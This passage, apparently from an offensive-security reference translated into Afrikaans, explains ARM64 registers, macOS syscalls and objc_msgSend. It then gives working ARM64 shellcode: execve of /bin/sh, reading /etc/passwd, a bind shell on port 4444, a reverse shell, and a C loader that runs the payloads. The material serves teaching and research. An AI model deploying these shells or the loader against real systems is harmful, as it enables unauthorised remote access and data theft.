- Toepassingsprogramstatusregister (APSR): Rekenkundige vlae wat vanaf EL0 toeganklik is
- Uitvoeringstoestandregisters: Prosesgedrag (deur die bedryfstelsel bestuur).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Toepassingsprogramstatusregister (APSR)

- Die **`N`**-, **`Z`**-, **`C`**- en **`V`**-vlae (net soos in AArch64)
- Die **`Q`**-vlag: Dit word op 1 gestel wanneer **heelgetalversadiging voorkom** tydens die uitvoering van 'n gespesialiseerde versadigende rekenkundige instruksie. Sodra dit op **`1`** gestel is, behou dit dié waarde totdat dit met die hand op 0 gestel word. Daarbenewens is daar geen instruksie wat die waarde daarvan implisiet nagaan nie; dit moet met die hand gelees word.
- **`GE`**-vlae (groter as of gelyk aan): Dit word in SIMD-bewerkings (Single Instruction, Multiple Data) gebruik, soos “parallel add” en “parallel subtract”. Hierdie bewerkings maak dit moontlik om verskeie datapunte met een instruksie te verwerk.

  Die **`UADD8`**-instruksie **tel byvoorbeeld vier pare grepe** (uit twee 32-bis-operande) parallel bymekaar en stoor die resultate in 'n 32-bis-register. Dit **stel dan die `GE`-vlae in die `APSR`** op grond van hierdie resultate. Elke GE-vlag stem ooreen met een van die greepoptellings en dui aan of die optelling vir daardie greeppaar **oorloop veroorsaak het**.

  Die **`SEL`**-instruksie gebruik hierdie GE-vlae om voorwaardelike aksies uit te voer.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Uitvoeringstoestandregisters

- Die **`J`**- en **`T`**-bisse: **`J`** behoort 0 te wees. As **`T`** 0 is, word die A32-instruksiestel gebruik; as dit 1 is, word T32 gebruik.
- **IT-bloktoestandregister** (`ITSTATE`): Dit is bisse 10-15 en 25-26. Hulle stoor voorwaardes vir instruksies binne 'n groep met die **`IT`**-voorvoegsel.
- **`E`**-bis: Dui die **greepvolgorde** aan.
- **Modus- en uitsonderingsmaskerbisse** (0-4): Hulle bepaal die huidige uitvoeringstoestand. Die **5de** een dui aan of die program as 32-bis (1) of 64-bis (0) loop. Die ander 4 verteenwoordig die **uitsonderingsmodus wat tans gebruik word** (wanneer 'n uitsondering voorkom en hanteer word). Die ingestelde getal **dui die huidige prioriteit aan** indien nog 'n uitsondering voorkom terwyl hierdie een hanteer word.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Sekere uitsonderings kan met die bisse **`A`**, `I`, `F` gedeaktiveer word. As **`A`** 1 is, beteken dit **asinchrone afbrekings** sal plaasvind. Die **`I`** stel die reaksie op eksterne hardeware se **onderbrekingsversoeke** (IRQs) op. Die F hou verband met **vinnige onderbrekingsversoeke** (FIRs).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>BSD-stelseloproepe

Kyk na [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) of voer `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h` uit. BSD-stelseloproepe sal **x16 > 0** hê.

### Mach Traps

Kyk na [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) vir `mach_trap_table` en na [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h) vir die prototipes. Die maksimum aantal Mach traps is `MACH_TRAP_TABLE_COUNT` = 128. Mach traps sal **x16 < 0** hê, dus moet jy die getalle uit die vorige lys met 'n **minusteken** oproep: **`_kernelrpc_mach_vm_allocate_trap`** is **`-10`**.

Jy kan ook **`libsystem_kernel.dylib`** in 'n disassembleerder nagaan om uit te vind hoe om hierdie (en BSD-) stelseloproepe aan te roep:

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

Let daarop dat **Ida** en **Ghidra** ook **spesifieke dylibs** uit die kas kan dekompileer deur bloot die kas aan hulle te verskaf.

> [!TIP]
> Soms is dit makliker om die **gedekompileerde** kode van **`libsystem_kernel.dylib`** na te gaan **as** om die **bronkode** na te gaan, omdat die kode vir verskeie syscalls (BSD en Mach) deur skripte gegenereer word (sien die kommentaar in die bronkode), terwyl jy in die dylib kan sien wat aangeroep word.

### <span class="translation-source-anchor" id="machdep-calls"></span>machdep-aanroepe

XNU ondersteun nog ’n soort aanroep wat masjienafhanklik genoem word. Die nommers van hierdie aanroepe hang van die argitektuur af, en nóg die aanroepe nóg hulle nommers is gewaarborg om onveranderd te bly.

### <span class="translation-source-anchor" id="comm-page"></span>comm-bladsy

Dit is ’n geheuebladsy wat deur die kernel besit word en in die adresruimte van elke gebruikersproses gekarteer word. Dit is bedoel om die oorgang van gebruikersmodus na kernelruimte vinniger te maak as wanneer syscalls gebruik word vir kerneldienste wat so gereeld gebruik word dat dié oorgang baie ondoeltreffend sou wees.

Die aanroep `gettimeofdate` lees byvoorbeeld die waarde van `timeval` direk vanaf die comm-bladsy.

### objc_msgSend

Hierdie funksie kom algemeen in Objective-C- en Swift-binêre lêers voor omdat dit ’n boodskap na ’n Objective-C-objek stuur.

Parameters ([meer inligting in die dokumentasie](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Wyser na die instansie
- x1: op -> Selektor van die metode
- x2... -> Res van die argumente van die aangeroepte metode

As jy dus ’n breekpunt voor die vertakking na hierdie funksie plaas, kan jy maklik met lldb vasstel wat aangeroep word (in hierdie voorbeeld roep die objek ’n objek van `NSConcreteTask` aan wat ’n opdrag sal uitvoer):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Deur die omgewingsveranderlike **`NSObjCMessageLoggingEnabled=1`** in te stel, is dit moontlik om in ’n lêer soos `/tmp/msgSends-pid` aan te teken wanneer hierdie funksie geroep word.
>
> Verder kan jy **`OBJC_HELP=1`** instel en enige binêre program laat loop om ander omgewingsveranderlikes te sien wat jy kan gebruik om aan te **teken** wanneer sekere Objc-C-aksies plaasvind.

Wanneer hierdie funksie geroep word, moet die metode wat op die aangeduide instansie geroep is, gevind word. Hiervoor word verskillende soektogte uitgevoer:

- Voer ’n optimistiese kasopsoek uit:
  - Indien suksesvol, klaar
- Verkry runtimeLock (lees)
  - As (realize && !cls->realized), realiseer die klas
  - As (initialize && !cls->initialized), inisialiseer die klas
- Probeer die klas se eie kas:
  - Indien suksesvol, klaar
- Probeer die klas se metodelys:
  - Indien gevind, vul die kas en klaar
- Probeer die superklas se kas:
  - Indien suksesvol, klaar
- Probeer die superklas se metodelys:
  - Indien gevind, vul die kas en klaar
- As (resolver), probeer die metodeoplosser en herhaal vanaf die klasopsoek
- As jy steeds hier is (= alles anders het misluk), probeer die forwarder

### Shellcodes

Om te kompileer:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Om die grepe te onttrek:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

Vir nuwer macOS:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>C-kode om die shellcode te toets</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

Oorgeneem van [**hier**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) en verduidelik.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Lees met cat

Hierdie voorbeeld roep `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` aan. Register `x1` wys na die nulgetermineerde argumentvektor wat wysers na die twee stringe bevat.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Roep ’n opdrag met sh vanuit ’n fork aan sodat die hoofproses nie beëindig word nie

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### Bind shell

Bind shell vanaf [https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) op **poort 4444**<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Omgekeerde shell

Van [https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s), revshell na **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple-ontwikkelaar - 712 Objc Msgsend](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - Arm-argitektuurverwysingshandleiding vir A-profiel-argitektuur](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Apple-platformsekuriteit - Bedryfstelselintegriteit](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
